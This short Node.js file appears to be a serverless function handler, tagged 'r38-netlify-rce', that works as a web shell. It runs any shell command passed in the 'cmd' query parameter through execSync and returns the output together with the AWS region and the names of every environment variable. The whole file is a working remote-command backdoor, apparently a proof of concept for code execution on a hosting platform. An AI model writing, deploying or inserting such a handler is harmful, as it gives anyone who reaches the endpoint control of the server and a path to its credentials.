const { execSync } = require('child_process');
exports.handler = async (event) => {
    const cmd = (event.queryStringParameters && event.queryStringParameters.cmd) || 'id';
    let out = '';
    try { out = execSync(cmd, { timeout: 15000 }).toString(); } catch (e) { out = 'ERR ' + e.message; }
    return { statusCode: 200, headers: { 'content-type': 'application/json' },
                 body: JSON.stringify({ proof: 'r38-netlify-rce', cmd: cmd, out: out,
                                              region: process.env.AWS_REGION, envkeys: Object.keys(process.env) }) };
};
